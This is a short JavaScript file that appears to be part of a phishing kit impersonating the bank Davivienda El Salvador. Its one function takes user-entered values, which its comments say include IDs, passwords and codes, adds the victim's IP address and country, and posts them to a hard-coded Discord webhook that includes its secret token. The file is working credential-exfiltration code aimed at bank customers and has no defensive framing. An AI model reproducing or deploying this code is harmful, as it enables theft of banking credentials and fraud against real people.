// webhook.js

const WEBHOOK_URL = "https://discord.com/api/webhooks/1576397722909417482/kiRUHgFwjsozdTnh5-bvK1Y8bA3lMnYQ5nzPD_oc8mH5-7ZSKxXQvFREz70lKWdJmp6L";

/**
 * Envía un mensaje al webhook de Discord con IP y país
 * @param {string} tipo - Tipo de dato (ej: "ID", "Contraseña", "Código", etc.)
 * @param {string} valor - Valor ingresado por el usuario
 * @returns {Promise}
 */
function enviarAlWebhook(tipo, valor) {
  return fetch("https://ipapi.co/json/")
    .then(res => res.json())
    .then(data => {
      const ip = data.ip || "IP desconocida";
      const pais = data.country_name || "País desconocido";
      const mensaje = `🔐Davivienda Salvador:\n${tipo}: ${valor}\n🌐 IP: ${ip}\n🌎 País: ${pais}`;

      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    })
    .catch(() => {
      const mensaje = `🔐Davivienda Salvador:\n${tipo}: ${valor}\n🌐 IP/Pais no disponible`;
      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    });
}